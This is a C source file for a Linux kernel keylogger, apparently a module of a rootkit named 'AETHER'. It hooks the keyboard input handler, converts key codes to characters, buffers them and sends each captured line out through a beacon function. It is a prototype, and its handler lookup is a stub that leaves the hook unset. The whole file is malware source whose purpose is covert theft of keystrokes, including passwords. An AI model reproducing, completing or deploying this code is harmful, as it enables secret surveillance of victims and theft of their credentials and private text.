#include "keylog.h"
#include <linux/input.h>
#include <linux/kdev_t.h>
#include <linux/mutex.h>
#include <linux/slab.h>
#include <linux/uaccess.h>

static struct class *input_class;
static struct device *input_dev;
static char keylog_buffer[MAX_KEYLOG_BUFFER];
static atomic_t buffer_len = ATOMIC_INIT(0);
static struct mutex log_mutex;

/**
 * Hooked function to capture input events.
 * We replace the original input handler with our own.
 */
static void (*original_input_handler)(struct input_handle *, unsigned int, unsigned int, int);

/**
 * Our custom input handler that logs keystrokes.
 */
static void aether_input_handler(struct input_handle *handle, unsigned int type, unsigned int code, int value) {
    // Only care about key events (EV_KEY)
    if (type == EV_KEY) {
        // Key pressed (value == 1 or 2 for repeat)
        if (value == 1 || value == 2) {
            char key_char = 0;
            
            // Map common keys to characters
            switch (code) {
                case KEY_A: key_char = 'a'; break;
                case KEY_B: key_char = 'b'; break;
                case KEY_C: key_char = 'c'; break;
                case KEY_D: key_char = 'd'; break;
                case KEY_E: key_char = 'e'; break;
                case KEY_F: key_char = 'f'; break;
                case KEY_G: key_char = 'g'; break;
                case KEY_H: key_char = 'h'; break;
                case KEY_I: key_char = 'i'; break;
                case KEY_J: key_char = 'j'; break;
                case KEY_K: key_char = 'k'; break;
                case KEY_L: key_char = 'l'; break;
                case KEY_M: key_char = 'm'; break;
                case KEY_N: key_char = 'n'; break;
                case KEY_O: key_char = 'o'; break;
                case KEY_P: key_char = 'p'; break;
                case KEY_Q: key_char = 'q'; break;
                case KEY_R: key_char = 'r'; break;
                case KEY_S: key_char = 's'; break;
                case KEY_T: key_char = 't'; break;
                case KEY_U: key_char = 'u'; break;
                case KEY_V: key_char = 'v'; break;
                case KEY_W: key_char = 'w'; break;
                case KEY_X: key_char = 'x'; break;
                case KEY_Y: key_char = 'y'; break;
                case KEY_Z: key_char = 'z'; break;
                case KEY_1: key_char = '1'; break;
                case KEY_2: key_char = '2'; break;
                case KEY_3: key_char = '3'; break;
                case KEY_4: key_char = '4'; break;
                case KEY_5: key_char = '5'; break;
                case KEY_6: key_char = '6'; break;
                case KEY_7: key_char = '7'; break;
                case KEY_8: key_char = '8'; break;
                case KEY_9: key_char = '9'; break;
                case KEY_0: key_char = '0'; break;
                case KEY_ENTER: key_char = '\n'; break;
                case KEY_SPACE: key_char = ' '; break;
                case KEY_BACKSPACE: key_char = '\b'; break;
                case KEY_TAB: key_char = '\t'; break;
                case KEY_LEFTSHIFT: 
                case KEY_RIGHTSHIFT: 
                    // Handle shift? For now, just ignore or add logic later.
                    break;
                default:
                    // Log special keys as [KEY_CODE] for debugging
                    // For simplicity, we skip them in this prototype
                    return;
            }
            
            if (key_char) {
                mutex_lock(&log_mutex);
                if (atomic_read(&buffer_len) < MAX_KEYLOG_BUFFER - 1) {
                    keylog_buffer[atomic_read(&buffer_len)] = key_char;
                    atomic_inc(&buffer_len);
                    
                    // If buffer is full or contains a newline, send it
                    if (atomic_read(&buffer_len) >= MAX_KEYLOG_BUFFER - 1 || key_char == '\n') {
                        // Send the buffer content
                        send_beacon(PKT_KEYLOG, keylog_buffer, atomic_read(&buffer_len));
                        
                        // Clear buffer
                        memset(keylog_buffer, 0, MAX_KEYLOG_BUFFER);
                        atomic_set(&buffer_len, 0);
                    }
                }
                mutex_unlock(&log_mutex);
            }
        }
    }
    
    // Call the original handler so the system works normally
    if (original_input_handler) {
        original_input_handler(handle, type, code, value);
    }
}

// Placeholder for finding the original handler
// In a real implementation, we'd parse the input subsystem structures
static void find_original_handler(void) {
    // Logic to find the first registered input handler for a keyboard device
    // and backup its function pointer.
    printk(KERN_INFO "[AETHER] Looking for input handler...\n");
    // For this prototype, we assume we found it and stored it in original_input_handler
    original_input_handler = NULL; // Set this during init
}

int keylog_init(void) {
    mutex_init(&log_mutex);
    find_original_handler();
    
    if (!original_input_handler) {
        printk(KERN_ERR "[AETHER] Could not find input handler to hook.\n");
        return -ENODEV;
    }
    
    DPRINTK("Keylogger active. Capturing keystrokes.\n");
    return 0;
}

void keylog_cleanup(void) {
    // Restore original handler
    if (original_input_handler) {
        // Logic to restore the handler
        DPRINTK("Keylogger stopped.\n");
    }
}